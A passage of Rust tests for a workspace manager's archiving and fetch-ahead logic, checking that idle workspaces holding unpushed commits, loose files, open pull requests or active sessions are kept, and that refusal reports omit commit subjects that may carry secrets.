    async fn once_expiry_deletes_a_workspaces_last_session_record_it_qualifies_for_the_day_archive()
    {
        let t = Expiring::new();
        let (id, worktree) = t.workspace().await;
        let exited = ["/bin/sh", "-c", "exit 0"].map(String::from);
        t.setup
            .terminals
            .start(id, &worktree, &exited, &[])
            .await
            .unwrap();
        let terminal = t.closed_terminal(id, &worktree).await;
        t.write(t.setup.me, t.settled(id, terminal));
        let mut tidy = t.tidy();

        tidy.pass().await;
        t.clock.advance(UNSHIPPED_QUIET_FOR * 2);
        tidy.pass().await;
        assert!(
            !t.setup.record(id).unwrap().deleted,
            "archived under a settled session"
        );

        t.wall.set(T + window());
        tidy.pass().await;
        t.clock.advance(UNSHIPPED_QUIET_FOR);
        tidy.pass().await;
        assert!(
            t.setup.record(id).unwrap().deleted,
            "kept after the session expired"
        );
    }
}

mod widened_archive {
    use super::*;
    use crate::clock::FakeClock;
    use crate::workspaces::tidy::{
        ArchiveRefusals, MERGED_QUIET_FOR, QuietArchive, Running, Tidy, UNSHIPPED_QUIET_FOR,
    };
    use foundry_proto::record::ArchiveRefused;

    #[derive(Default)]
    pub(super) struct Factory(Mutex<Vec<SessionId>>);

    impl Running for Factory {
        fn factory_sessions(&self) -> Vec<SessionId> {
            self.0.lock().unwrap().clone()
        }

        fn at_rest(&self, _: SessionId) -> bool {
            true
        }

        fn expire_settled(&self) -> futures::future::BoxFuture<'_, ()> {
            Box::pin(async {})
        }
    }

    pub(super) struct Widening {
        pub(super) setup: Setup,
        pub(super) remote: Remote,
        pub(super) clock: Arc<FakeClock>,
        pub(super) factory: Arc<Factory>,
        refusals: ArchiveRefusals,
    }

    impl Widening {
        pub(super) fn new() -> Self {
            let setup = Setup::new();
            let remote = setup.project(&[
                ("README.md", "hello\n"),
                (
                    ".gitignore",
                    "target/\nplain/\nnode_modules/\n.venv/\n.env\n.DS_Store\n",
                ),
            ]);
            Widening {
                setup,
                remote,
                clock: Arc::new(FakeClock::new()),
                factory: Arc::default(),
                refusals: ArchiveRefusals::default(),
            }
        }

        pub(super) async fn unshipped(&self, name: &str) -> (WorkspaceId, PathBuf) {
            let id = self.setup.create(&self.remote, "main", name).await;
            let worktree = self.setup.workspaces.worktree(id).await.unwrap();
            self.exited(id, &worktree).await;
            (id, worktree)
        }

        pub(super) async fn pushed(&self, name: &str) -> (WorkspaceId, PathBuf, String) {
            let (id, worktree) = self.unshipped(name).await;
            Self::push(id, worktree)
        }

        async fn pushed_on(&self, branch: &str) -> (WorkspaceId, PathBuf, String) {
            let checkout = Checkout::NewBranch {
                base: "main".into(),
                branch: Some(branch.into()),
            };
            let id = self
                .setup
                .make(&self.remote, branch, checkout, Provision::Own, None)
                .await
                .unwrap();
            let worktree = self.setup.workspaces.worktree(id).await.unwrap();
            self.exited(id, &worktree).await;
            Self::push(id, worktree)
        }

        fn push(id: WorkspaceId, worktree: PathBuf) -> (WorkspaceId, PathBuf, String) {
            git(&worktree, &["commit", "-q", "--allow-empty", "-m", "done"]);
            git(&worktree, &["push", "-q", "origin", "HEAD"]);
            let head = git(&worktree, &["rev-parse", "HEAD"]).trim().to_owned();
            (id, worktree, head)
        }

        pub(super) async fn exited(&self, id: WorkspaceId, cwd: &Path) -> TerminalId {
            let argv = ["/bin/sh", "-c", "exit 0"].map(String::from);
            let terminal = self
                .setup
                .terminals
                .start(id, cwd, &argv, &[])
                .await
                .unwrap();
            let deadline = Instant::now() + WAIT;
            while !self
                .setup
                .terminals_of(id)
                .iter()
                .any(|r| r.body.id == terminal && r.body.state == TerminalState::Exited)
            {
                assert!(Instant::now() < deadline, "the terminal never exited");
                tokio::time::sleep(Duration::from_millis(20)).await;
            }
            terminal
        }

        pub(super) fn tidy(&self, answer: &str) -> Tidy {
            let (workspaces, _) = with_gh(&self.setup, answer);
            Tidy::new(
                Arc::new(workspaces),
                self.factory.clone(),
                self.clock.clone(),
                self.refusals.clone(),
            )
        }

        pub(super) async fn quiet(&self, tidy: &mut Tidy, quiet_for: Duration) {
            tidy.pass().await;
            self.clock.advance(quiet_for);
            tidy.pass().await;
        }

        pub(super) fn session(
            &self,
            id: WorkspaceId,
            terminal: TerminalId,
            state: SessionState,
        ) -> SessionId {
            let session = SessionId::random();
            let mut store = self.setup.store.lock().unwrap();
            let record = AnyRecord::Session(Record {
                owner: self.setup.me,
                version: store.own_next_version().unwrap(),
                deleted: false,
                body: Session {
                    provider: foundry_proto::factory::Provider::Claude,
                    id: session,
                    workspace: id,
                    terminal,
                    model: "claude-opus-5-5".into(),
                    ran_model: None,
                    state,
                    name: None,
                    since: None,
                    folder: None,
                    conversation: None,
                    transcript: None,
                    resumed_from: None,
                    account: None,
                    run: None,
                    origin: None,
                    director_thread: false,
                    cut_off: false,
                },
            });
            store.apply(&record, self.setup.me).unwrap();
            session
        }

        pub(super) fn live(&self, id: WorkspaceId) -> bool {
            !self.setup.record(id).unwrap().deleted
        }

        fn refused(&self) -> Vec<WorkspaceId> {
            crate::machine::Refusals::latest(&self.refusals)
                .into_iter()
                .map(|r| r.workspace)
                .collect()
        }

        pub(super) fn sampled(&self) -> Vec<ArchiveRefused> {
            crate::machine::write_sample(
                &self.setup.store,
                self.setup.me,
                self.setup.data.path(),
                &self.refusals,
            )
            .unwrap()
            .body
            .archive_refused
        }

        fn branch_kept(&self, branch: &str) {
            let clone = self.setup.clone_of(self.remote.project);
            git(
                &clone,
                &["rev-parse", "--verify", &format!("refs/heads/{branch}")],
            );
        }

        async fn by_hand(&self, id: WorkspaceId) -> String {
            self.setup
                .workspaces
                .archive(id, false)
                .await
                .unwrap_err()
                .to_string()
        }
    }

    pub(super) fn pr(state: &str, head: &str) -> String {
        format!(
            r#"[{{"number":7,"title":"Ship it","url":"https://github.com/o/r/pull/7","state":"{state}","isDraft":false,"reviewDecision":"APPROVED","statusCheckRollup":[],"headRefOid":"{head}"}}]"#
        )
    }

    #[tokio::test]
    async fn a_workspace_with_nothing_left_in_it_quiet_for_a_day_is_archived_keeping_its_branch() {
        let t = Widening::new();
        let (id, worktree) = t.unshipped("left behind").await;
        let mut tidy = t.tidy("[]");

        t.quiet(&mut tidy, UNSHIPPED_QUIET_FOR).await;

        assert!(!t.live(id), "an empty workspace quiet for a day was kept");
        assert!(!worktree.exists());
        t.branch_kept("left-behind");
        assert!(t.refused().is_empty());
        assert!(t.sampled().is_empty());
    }

    #[tokio::test]
    async fn a_workspace_with_nothing_left_in_it_is_kept_a_second_short_of_a_day() {
        let t = Widening::new();
        let (id, worktree) = t.unshipped("almost").await;
        let mut tidy = t.tidy("[]");

        t.quiet(&mut tidy, UNSHIPPED_QUIET_FOR - Duration::from_secs(1))
            .await;

        assert!(t.live(id), "archived before a full quiet day");
        assert!(worktree.exists());
        assert!(t.refused().is_empty());
    }

    #[tokio::test]
    async fn a_running_shell_keeps_its_workspace_without_a_refusal() {
        let t = Widening::new();
        let (id, worktree) = t.unshipped("shell").await;
        t.setup.sleeper(id, &worktree).await;
        let mut tidy = t.tidy("[]");

        t.quiet(&mut tidy, UNSHIPPED_QUIET_FOR * 2).await;

        assert!(t.live(id), "archived under a running shell");
        assert!(t.refused().is_empty());
    }

    #[tokio::test]
    async fn an_idle_or_finished_session_keeps_its_workspace_without_a_refusal() {
        for state in [SessionState::Idle, SessionState::Finished] {
            let t = Widening::new();
            let (id, worktree) = t.unshipped("talked").await;
            let terminal = t.exited(id, &worktree).await;
            t.session(id, terminal, state);
            let mut tidy = t.tidy("[]");

            t.quiet(&mut tidy, UNSHIPPED_QUIET_FOR * 2).await;

            assert!(t.live(id), "{state:?}: archived with a session");
            assert!(worktree.exists());
            assert!(t.refused().is_empty(), "{state:?}: listed as refused");
        }
    }

    #[tokio::test]
    async fn a_commit_never_pushed_is_refused_and_listed_in_the_next_sample() {
        let t = Widening::new();
        let (id, worktree) = t.unshipped("local").await;
        git(&worktree, &["commit", "-q", "--allow-empty", "-m", "mine"]);
        let hash = git(&worktree, &["rev-parse", "--short", "HEAD"]);
        let mut tidy = t.tidy("[]");

        t.quiet(&mut tidy, UNSHIPPED_QUIET_FOR).await;

        assert!(t.live(id), "a commit only here went with its workspace");
        assert!(worktree.exists());
        let by_hand = t.by_hand(id).await;
        assert!(by_hand.contains("mine"), "{by_hand}");
        assert_eq!(
            t.sampled(),
            [ArchiveRefused {
                workspace: id,
                reason: by_hand.replace(&format!("{} mine", hash.trim()), hash.trim()),
            }]
        );
    }

    #[tokio::test]
    async fn a_pushed_branch_with_a_commit_on_no_remote_is_refused() {
        let t = Widening::new();
        let (id, worktree, _) = t.pushed("ahead").await;
        git(&worktree, &["commit", "-q", "--allow-empty", "-m", "after"]);
        let mut tidy = t.tidy("[]");

        t.quiet(&mut tidy, UNSHIPPED_QUIET_FOR).await;

        assert!(t.live(id));
        assert_eq!(t.refused(), [id]);
    }

    #[tokio::test]
    async fn uncommitted_work_is_refused_and_kept() {
        let t = Widening::new();
        let (id, worktree) = t.unshipped("loose").await;
        std::fs::write(worktree.join("notes.txt"), "mine").unwrap();
        let mut tidy = t.tidy("[]");

        t.quiet(&mut tidy, UNSHIPPED_QUIET_FOR).await;

        assert!(t.live(id));
        assert_eq!(
            std::fs::read_to_string(worktree.join("notes.txt")).unwrap(),
            "mine"
        );
        assert_eq!(t.refused(), [id]);
    }

    #[tokio::test]
    async fn a_running_factory_session_refuses_the_widened_archive() {
        let t = Widening::new();
        let (id, worktree) = t.unshipped("factory").await;
        let terminal = t.setup.sleeper(id, &worktree).await;
        let session = t.session(id, terminal, SessionState::Working);
        let last_change = t.setup.workspaces.inner.last_change(id).await.unwrap();

        let refused = t
            .setup
            .workspaces
            .archive_quiet(id, QuietArchive::Unshipped { last_change }, move || {
                vec![session]
            })
            .await
            .unwrap_err();

        assert!(
            matches!(refused, WorkspaceError::Dirty(dirty) if dirty.factory_sessions == [session])
        );
        assert!(t.live(id));
        assert!(t.setup.terminals_of(id).iter().all(|r| !r.deleted));
    }

    #[tokio::test]
    async fn an_ignored_file_no_tool_makes_again_is_refused_and_kept() {
        let t = Widening::new();
        let (id, worktree) = t.unshipped("secrets").await;
        std::fs::write(worktree.join(".env"), "TOKEN=mine").unwrap();
        let mut tidy = t.tidy("[]");

        t.quiet(&mut tidy, UNSHIPPED_QUIET_FOR).await;

        assert!(t.live(id), ".env went with its workspace");
        assert_eq!(
            std::fs::read_to_string(worktree.join(".env")).unwrap(),
            "TOKEN=mine"
        );
        assert_eq!(t.refused(), [id]);
        assert!(t.sampled()[0].reason.contains(".env"));
    }

    #[tokio::test]
    async fn a_pull_request_github_could_not_answer_for_is_refused() {
        let t = Widening::new();
        let (id, worktree, _) = t.pushed("unsure").await;
        let mut tidy = t.tidy("not json");

        t.quiet(&mut tidy, UNSHIPPED_QUIET_FOR).await;

        assert!(t.live(id), "archived without knowing its pull request");
        assert!(worktree.exists());
        let sampled = t.sampled();
        assert_eq!(sampled.len(), 1);
        assert_eq!(sampled[0].workspace, id);
        assert!(
            sampled[0].reason.contains("unsure"),
            "{}",
            sampled[0].reason
        );
    }

    #[tokio::test]
    async fn an_open_pull_request_keeps_its_workspace_without_a_refusal() {
        let t = Widening::new();
        let (id, worktree, head) = t.pushed("open").await;
        let mut tidy = t.tidy(&pr("OPEN", &head));

        t.quiet(&mut tidy, UNSHIPPED_QUIET_FOR * 2).await;

        assert!(t.live(id), "an open pull request's workspace was archived");
        assert!(worktree.exists());
        assert!(t.refused().is_empty());
    }

    #[tokio::test]
    async fn a_closed_pull_request_with_nothing_unpushed_is_archived_after_a_day() {
        let t = Widening::new();
        let (id, worktree, head) = t.pushed("closed").await;
        let mut tidy = t.tidy(&pr("CLOSED", &head));

        t.quiet(&mut tidy, MERGED_QUIET_FOR * 3).await;
        assert!(t.live(id), "a closed pull request went with the hour rule");

        t.clock.advance(UNSHIPPED_QUIET_FOR);
        tidy.pass().await;
        assert!(!t.live(id), "a closed, quiet workspace was kept");
        assert!(!worktree.exists());
        t.branch_kept("closed");
        assert!(t.refused().is_empty());
    }

    #[tokio::test]
    async fn a_refusal_put_right_before_the_next_tidy_is_archived_and_leaves_the_sample() {
        let t = Widening::new();
        let (id, worktree) = t.unshipped("tidied").await;
        std::fs::write(worktree.join("notes.txt"), "mine").unwrap();
        let mut tidy = t.tidy("[]");
        t.quiet(&mut tidy, UNSHIPPED_QUIET_FOR).await;
        assert_eq!(t.sampled().len(), 1);

        std::fs::remove_file(worktree.join("notes.txt")).unwrap();
        tidy.pass().await;

        assert!(!t.live(id), "kept with nothing left to lose");
        assert!(t.refused().is_empty());
        assert!(t.sampled().is_empty());
    }

    #[tokio::test]
    async fn a_refused_workspace_archived_by_hand_leaves_the_sample_at_once() {
        let t = Widening::new();
        let (id, worktree) = t.unshipped("by hand").await;
        std::fs::write(worktree.join("notes.txt"), "mine").unwrap();
        let mut tidy = t.tidy("[]");
        t.quiet(&mut tidy, UNSHIPPED_QUIET_FOR).await;
        assert_eq!(t.sampled().len(), 1);

        t.setup.workspaces.archive(id, true).await.unwrap();

        assert!(
            t.sampled().is_empty(),
            "an archived workspace is still listed"
        );
    }

    #[tokio::test]
    async fn a_refused_workspace_that_stops_qualifying_leaves_the_sample() {
        let t = Widening::new();
        let (id, worktree) = t.unshipped("resumed").await;
        std::fs::write(worktree.join("notes.txt"), "mine").unwrap();
        let mut tidy = t.tidy("[]");
        t.quiet(&mut tidy, UNSHIPPED_QUIET_FOR).await;
        assert_eq!(t.refused(), [id]);

        let terminal = t.exited(id, &worktree).await;
        t.session(id, terminal, SessionState::Idle);
        t.clock.advance(UNSHIPPED_QUIET_FOR);
        tidy.pass().await;

        assert!(t.live(id));
        assert!(t.refused().is_empty());
        assert!(t.sampled().is_empty());
    }

    #[tokio::test]
    async fn a_merged_pull_request_quiet_for_an_hour_still_archives() {
        let t = Widening::new();
        let (id, worktree, head) = t.pushed("merged").await;
        let mut tidy = t.tidy(&pr("MERGED", &head));

        t.quiet(&mut tidy, MERGED_QUIET_FOR).await;

        assert!(!t.live(id));
        assert!(!worktree.exists());
        t.branch_kept("merged");
    }

    #[tokio::test]
    async fn a_merged_workspace_the_hour_rule_refuses_is_not_listed() {
        let t = Widening::new();
        let (id, worktree, head) = t.pushed("merged kept").await;
        std::fs::write(worktree.join("notes.txt"), "mine").unwrap();
        let mut tidy = t.tidy(&pr("MERGED", &head));

        t.quiet(&mut tidy, UNSHIPPED_QUIET_FOR * 2).await;

        assert!(t.live(id));
        assert!(t.refused().is_empty());
        assert!(t.sampled().is_empty());
    }

    #[tokio::test]
    async fn a_worktree_off_its_branch_with_nothing_unpushed_is_refused_off_upstream() {
        for (name, step) in [
            ("detached", &["checkout", "-q", "--detach"][..]),
            ("elsewhere", &["checkout", "-q", "-b", "other"][..]),
        ] {
            let t = Widening::new();
            let (id, worktree, _) = t.pushed(name).await;
            git(&worktree, step);
            let last_change = t.setup.workspaces.inner.last_change(id).await.unwrap();

            let refused = t
                .setup
                .workspaces
                .archive_quiet(id, QuietArchive::Unshipped { last_change }, Vec::new)
                .await
                .unwrap_err();

            assert!(
                matches!(&refused, WorkspaceError::OffUpstream(branch) if branch == name),
                "{name}: {refused}"
            );
            assert!(t.live(id));
            assert!(worktree.exists());
        }
    }

    #[tokio::test]
    async fn the_off_upstream_guard_refuses_a_worktree_on_its_branch_with_a_commit_on_no_remote() {
        let t = Widening::new();
        let (_, worktree, _) = t.pushed("ahead").await;
        let inner = &t.setup.workspaces.inner;
        inner.refuse_off_upstream(&worktree, "ahead").await.unwrap();

        git(&worktree, &["commit", "-q", "--allow-empty", "-m", "mine"]);
        let refused = inner
            .refuse_off_upstream(&worktree, "ahead")
            .await
            .unwrap_err();

        assert!(
            matches!(&refused, WorkspaceError::OffUpstream(branch) if branch == "ahead"),
            "{refused}"
        );
    }

    pub(super) async fn moved_on_elsewhere(
        t: &Widening,
        name: &str,
    ) -> (WorkspaceId, PathBuf, String) {
        moved_on(t.pushed(name).await)
    }

    fn moved_on(
        (id, worktree, _): (WorkspaceId, PathBuf, String),
    ) -> (WorkspaceId, PathBuf, String) {
        git(&worktree, &["commit", "-q", "--allow-empty", "-m", "later"]);
        git(&worktree, &["push", "-q", "origin", "HEAD"]);
        let later = git(&worktree, &["rev-parse", "HEAD"]).trim().to_owned();
        git(&worktree, &["reset", "-q", "--hard", "HEAD~1"]);
        (id, worktree, later)
    }

    #[tokio::test]
    async fn an_open_pull_request_whose_head_moved_past_this_worktree_keeps_it() {
        let t = Widening::new();
        let (id, worktree, later) = moved_on_elsewhere(&t, "behind").await;
        let mut tidy = t.tidy(&pr("OPEN", &later));

        t.quiet(&mut tidy, UNSHIPPED_QUIET_FOR * 2).await;

        assert!(t.live(id), "archived under an open pull request");
        assert!(worktree.exists());
        assert!(t.refused().is_empty());
    }

    #[tokio::test]
    async fn an_open_pull_request_on_a_head_this_machine_has_not_fetched_keeps_it() {
        let t = Widening::new();
        let (id, worktree, _) = t.pushed("stale").await;
        let mut tidy = t.tidy(&pr("OPEN", &"f".repeat(40)));

        t.quiet(&mut tidy, UNSHIPPED_QUIET_FOR * 2).await;

        assert!(t.live(id), "archived under an open pull request");
        assert!(worktree.exists());
        assert!(t.refused().is_empty());
    }

    #[tokio::test]
    async fn a_branch_on_a_remote_github_could_not_answer_for_is_refused() {
        let t = Widening::new();
        let (id, worktree, _) = moved_on_elsewhere(&t, "unanswered").await;
        let mut tidy = t.tidy("not json");

        t.quiet(&mut tidy, UNSHIPPED_QUIET_FOR).await;

        assert!(t.live(id), "archived without knowing its pull request");
        assert!(worktree.exists());
        assert_eq!(t.refused(), [id]);
    }

    #[tokio::test]
    async fn an_open_pull_request_on_a_slashed_branch_whose_head_moved_past_this_worktree_keeps_it()
    {
        let t = Widening::new();
        let (id, worktree, later) = moved_on(t.pushed_on("feat/behind").await);
        let mut tidy = t.tidy(&pr("OPEN", &later));

        t.quiet(&mut tidy, UNSHIPPED_QUIET_FOR * 2).await;

        assert!(t.live(id), "archived under an open pull request");
        assert!(worktree.exists());
        assert!(t.refused().is_empty());
    }

    fn github_fails_once(t: &Widening) -> PathBuf {
        use std::os::unix::fs::PermissionsExt;
        let dir = t.setup.remotes.path().join("gh");
        let asked = dir.join("asked");
        let failed = dir.join("failed");
        std::fs::write(
            dir.join("gh"),
            format!(
                "#!/bin/sh\nprintf '%s\\n' \"$*\" >> '{}'\nif [ ! -e '{}' ]; then : > '{}'; exit 1; fi\necho '[]'\n",
                asked.display(),
                failed.display(),
                failed.display()
            ),
        )
        .unwrap();
        std::fs::set_permissions(dir.join("gh"), std::fs::Permissions::from_mode(0o755)).unwrap();
        asked
    }

    #[tokio::test]
    async fn a_pull_request_read_github_could_not_answer_is_refused_though_it_answers_the_next_ask()
    {
        let t = Widening::new();
        let (id, worktree, _) = t.pushed("flaky").await;
        let mut tidy = t.tidy("[]");
        github_fails_once(&t);

        t.quiet(&mut tidy, UNSHIPPED_QUIET_FOR).await;

        assert!(
            t.live(id),
            "archived on a second ask after the first went unanswered"
        );
        assert!(worktree.exists());
        assert_eq!(t.refused(), [id]);
    }

    #[tokio::test]
    async fn a_quiet_day_asks_github_once_for_a_pushed_branch() {
        let t = Widening::new();
        let (id, _, _) = t.pushed("asked once").await;
        let mut tidy = t.tidy("[]");
        let asked = t.setup.remotes.path().join("gh").join("asked");
        let _ = std::fs::remove_file(&asked);

        t.quiet(&mut tidy, UNSHIPPED_QUIET_FOR).await;

        assert!(!t.live(id));
        assert_eq!(std::fs::read_to_string(&asked).unwrap().lines().count(), 1);
    }

    #[tokio::test]
    async fn a_workspace_whose_pull_request_cannot_be_read_is_refused() {
        let t = Widening::new();
        let (id, worktree) = t.unshipped("unreadable").await;
        let mut tidy = t.tidy("[]");
        tidy.pass().await;
        std::fs::write(worktree.join(".git"), "not a worktree").unwrap();

        t.clock.advance(UNSHIPPED_QUIET_FOR);
        tidy.pass().await;

        assert!(t.live(id), "archived without reading its branch");
        assert_eq!(t.refused(), [id]);
    }

    #[tokio::test]
    async fn a_working_factory_session_keeps_its_workspace_without_a_refusal() {
        let t = Widening::new();
        let (id, worktree) = t.unshipped("building").await;
        let terminal = t.setup.sleeper(id, &worktree).await;
        let session = t.session(id, terminal, SessionState::Working);
        t.factory.0.lock().unwrap().push(session);
        let mut tidy = t.tidy("[]");

        t.quiet(&mut tidy, UNSHIPPED_QUIET_FOR * 2).await;

        assert!(t.live(id), "archived under a factory session");
        assert!(t.setup.terminals_of(id).iter().all(|r| !r.deleted));
        assert!(t.refused().is_empty());
    }

    #[tokio::test]
    async fn a_workspace_used_after_the_pass_found_it_quiet_for_a_day_is_not_archived() {
        let t = Widening::new();
        let (id, worktree) = t.unshipped("used").await;
        let inner = &t.setup.workspaces.inner;
        let quiet = inner.last_change(id).await.unwrap();

        t.exited(id, &worktree).await;
        let refused = t
            .setup
            .workspaces
            .archive_quiet(id, QuietArchive::Unshipped { last_change: quiet }, Vec::new)
            .await
            .unwrap_err();
        assert!(matches!(refused, WorkspaceError::Used(w) if w == id));
        assert!(t.live(id));
        assert!(worktree.exists());

        let quiet = inner.last_change(id).await.unwrap();
        t.setup
            .workspaces
            .archive_quiet(id, QuietArchive::Unshipped { last_change: quiet }, Vec::new)
            .await
            .unwrap();
        assert!(!t.live(id));
    }

    #[tokio::test]
    async fn a_workspace_whose_session_ended_is_archived_after_a_quiet_day() {
        let t = Widening::new();
        let (id, worktree) = t.unshipped("ended").await;
        let terminal = t.exited(id, &worktree).await;
        let session = t.session(id, terminal, SessionState::Finished);
        {
            let mut store = t.setup.store.lock().unwrap();
            let ended = AnyRecord::Session(Record {
                owner: t.setup.me,
                version: store.own_next_version().unwrap(),
                deleted: true,
                body: Session {
                    provider: foundry_proto::factory::Provider::Claude,
                    id: session,
                    workspace: id,
                    terminal,
                    model: "claude-opus-5-5".into(),
                    ran_model: None,
                    state: SessionState::Finished,
                    name: None,
                    since: None,
                    folder: None,
                    conversation: None,
                    transcript: None,
                    resumed_from: None,
                    account: None,
                    run: None,
                    origin: None,
                    director_thread: false,
                    cut_off: false,
                },
            });
            store.apply(&ended, t.setup.me).unwrap();
        }
        let mut tidy = t.tidy("[]");

        t.quiet(&mut tidy, UNSHIPPED_QUIET_FOR).await;

        assert!(!t.live(id), "an ended session kept its workspace");
        assert!(t.refused().is_empty());
    }

    #[tokio::test]
    async fn a_sampled_refusal_names_unpushed_commits_by_hash_without_their_subjects() {
        let t = Widening::new();
        let (id, worktree) = t.unshipped("leaky").await;
        git(
            &worktree,
            &[
                "commit",
                "-q",
                "--allow-empty",
                "-m",
                "set API_KEY=sk-live-abc123",
            ],
        );
        let hash = git(&worktree, &["rev-parse", "--short", "HEAD"]);
        let mut tidy = t.tidy("[]");

        t.quiet(&mut tidy, UNSHIPPED_QUIET_FOR).await;

        let sampled = t.sampled();
        assert_eq!(sampled.len(), 1);
        assert!(
            sampled[0].reason.contains(hash.trim()),
            "{}",
            sampled[0].reason
        );
        assert!(
            !sampled[0].reason.contains("sk-live"),
            "{}",
            sampled[0].reason
        );
        assert!(
            !sampled[0].reason.contains("API_KEY"),
            "{}",
            sampled[0].reason
        );
        assert!(t.live(id));
    }
}

mod fetch_ahead {
    use super::*;
    use crate::clock::FakeClock;

    const FRESH: Duration = Duration::from_secs(119);
    const STALE: Duration = Duration::from_secs(120);
    const LONG_AGO: Duration = Duration::from_secs(200);

    struct Ahead {
        setup: Setup,
        clock: Arc<FakeClock>,
        remote: Remote,
    }

    impl Ahead {
        fn new() -> Self {
            Self::with(None)
        }

        fn with(secrets: Option<Arc<dyn Secrets>>) -> Self {
            let mut setup = Setup::with_git_log(secrets.clone());
            let clock = setup.clock.clone();
            setup.workspaces = Self::workspaces(&setup, secrets);
            let remote = setup.project(&[("README.md", "hello\n")]);
            Self {
                setup,
                clock,
                remote,
            }
        }

        fn workspaces(setup: &Setup, secrets: Option<Arc<dyn Secrets>>) -> Workspaces {
            let workspaces = Workspaces::with_git_within(
                setup.me,
                setup.store.clone(),
                setup.data.path(),
                setup.terminals.clone(),
                GIT_WITHIN,
            )
            .with_git(&setup.data.path().join("git-wrapper.sh"))
            .with_clock(setup.clock.clone());
            match secrets {
                Some(secrets) => workspaces.with_secrets(secrets),
                None => workspaces,
            }
        }

        async fn round(&self) {
            for task in self.setup.workspaces.inner.fetch_ahead_round().await {
                task.await.unwrap();
            }
        }

        fn mark(&self) -> usize {
            self.setup.git_calls().len()
        }

        fn calls_since(&self, mark: usize, command: &str) -> Vec<(bool, PathBuf, String)> {
            self.setup
                .git_calls()
                .into_iter()
                .skip(mark)
                .filter(|(_, _, args, _, _)| args.split_whitespace().any(|a| a == command))
                .map(|(token, dir, args, _, _)| (token, dir, args))
                .collect()
        }

        async fn head(&self, id: WorkspaceId) -> String {
            let worktree = self.setup.workspaces.worktree(id).await.unwrap();
            git(&worktree, &["rev-parse", "HEAD"]).trim().to_owned()
        }

        fn wrap(&self, header: &str) {
            let wrapper = self.setup.data.path().join("git-wrapper.sh");
            let script = std::fs::read_to_string(&wrapper).unwrap().replacen(
                "#!/bin/sh\n",
                &format!("#!/bin/sh\n{header}\n"),
                1,
            );
            std::fs::write(&wrapper, script).unwrap();
        }

        fn hold_downloads(&self, on_start: &str) -> PathBuf {
            let release = self.setup.data.path().join("release");
            self.wrap(&format!(
                "case \"$(pwd -P)\" in */fetches/*) case \" $* \" in *\" fetch \"*\"+refs/heads/\"*) {on_start}; \
                 while [ ! -e '{}' ]; do sleep 0.1; done;; esac;; esac",
                release.display()
            ));
            release
        }

        fn pause_after_download(&self) -> (PathBuf, PathBuf) {
            let blocked = self.setup.data.path().join("blocked");
            let release = self.setup.data.path().join("release");
            self.wrap(&format!(
                "case \"$(pwd -P)\" in */fetches/*) case \" $* \" in *\" ls-remote \"*) touch '{}'; \
                 while [ ! -e '{}' ]; do sleep 0.1; done;; esac;; esac",
                blocked.display(),
                release.display()
            ));
            (blocked, release)
        }

        async fn until_exists(&self, path: &Path) {
            let deadline = Instant::now() + WAIT;
            while !path.exists() {
                assert!(
                    Instant::now() < deadline,
                    "{} never appeared",
                    path.display()
                );
                tokio::time::sleep(Duration::from_millis(20)).await;
            }
        }

        fn origin(&self, branch: &str) -> String {
            let clone = self.setup.clone_of(self.remote.project);
            git(
                &clone,
                &["rev-parse", &format!("refs/remotes/origin/{branch}")],
            )
            .trim()
            .to_owned()
        }

        fn ahead_repos(&self) -> Vec<String> {
            let dir = self.setup.data.path().join("fetches");
            if dir.exists() {
                names_in(&dir)
                    .into_iter()
                    .filter(|name| name.ends_with(".git"))
                    .collect()
            } else {
                Vec::new()
            }
        }
    }

    mod reuses_the_clones_objects {
        use super::*;

        async fn cloned() -> Ahead {
            let t = Ahead::with(Some(secrets_with_token()));
            t.setup.factory_on(t.remote.project, "rawphp");
            for n in 0..5 {
                t.remote.push("main", &[(&format!("{n}.md"), "history\n")]);
            }
            t.setup.create(&t.remote, "main", "first").await;
            t.clock.advance(LONG_AGO);
            t
        }

        fn restart(t: &mut Ahead) {
            t.setup.workspaces = Ahead::workspaces(&t.setup, Some(secrets_with_token()));
        }

        async fn limit_git_to(t: &mut Ahead, limit: Duration) {
            let deadline = Instant::now() + WAIT;
            loop {
                if let Some(inner) = Arc::get_mut(&mut t.setup.workspaces.inner) {
                    inner.git_within = limit;
                    return;
                }
                assert!(Instant::now() < deadline, "the workspaces stay shared");
                tokio::time::sleep(Duration::from_millis(20)).await;
            }
        }

        fn count_downloads(t: &Ahead) {
            let data = t.setup.data.path();
            t.wrap(&format!(
                "case \"$(pwd -P)\" in */fetches/*) case \" $* \" in *\" ls-remote \"*) \
                 git count-objects -v > '{}';; *\"+refs/heads/\"*) git count-objects -v > '{}';; \
                 esac;; esac",
                data.join("after").display(),
                data.join("before").display()
            ));
        }

        fn downloaded(t: &Ahead) -> u64 {
            let count = |name: &str| -> u64 {
                std::fs::read_to_string(t.setup.data.path().join(name))
                    .unwrap()
                    .lines()
                    .filter_map(|line| {
                        line.strip_prefix("count:")
                            .or_else(|| line.strip_prefix("in-pack:"))
                    })
                    .map(|n| n.trim().parse::<u64>().unwrap())
                    .sum()
            };
            count("after") - count("before")
        }

        fn lent(t: &Ahead, mark: usize) -> Vec<(bool, PathBuf, String)> {
            t.calls_since(mark, "fetch")
                .into_iter()
                .filter(|(_, dir, args)| {
                    dir.to_string_lossy().contains("/fetches/") && !args.contains("+refs/heads/")
                })
                .collect()
        }

        fn kept_objects(t: &Ahead) -> PathBuf {
            t.setup
                .data
                .path()
                .join("fetches")
                .join(format!("{}-ahead.objects", t.remote.project))
        }

        fn kept_refs(t: &Ahead) -> Vec<String> {
            lock(&t.setup.workspaces.inner.kept)[&t.remote.project]
                .refs
                .keys()
                .cloned()
                .collect()
        }

        #[tokio::test]
        async fn the_first_round_downloads_only_what_the_clone_lacks() {
            let t = cloned().await;
            t.remote.push("main", &[("A.md", "a\n")]);
            count_downloads(&t);

            t.round().await;

            assert_eq!(downloaded(&t), 3);
            assert_eq!(t.origin("main"), t.setup.remote_at(&t.remote, "main"));
        }

        #[tokio::test]
        async fn the_first_round_after_a_restart_downloads_only_what_the_clone_lacks() {
            let mut t = cloned().await;
            t.round().await;
            restart(&mut t);
            t.remote.push("main", &[("A.md", "a\n")]);
            t.clock.advance(LONG_AGO);
            count_downloads(&t);

            t.round().await;

            assert_eq!(downloaded(&t), 3);
            assert_eq!(t.origin("main"), t.setup.remote_at(&t.remote, "main"));
        }

        #[tokio::test]
        async fn every_branch_and_tag_of_the_clone_is_lent() {
            let mut t = cloned().await;
            let src = t.remote.src();
            for n in 0..3 {
                t.remote
                    .push("feature", &[(&format!("feature-{n}.md"), "feature\n")]);
            }
            git(&src, &["tag", "-a", "-m", "release", "v1", "feature"]);
            git(&src, &["push", "-q", "origin", "v1"]);
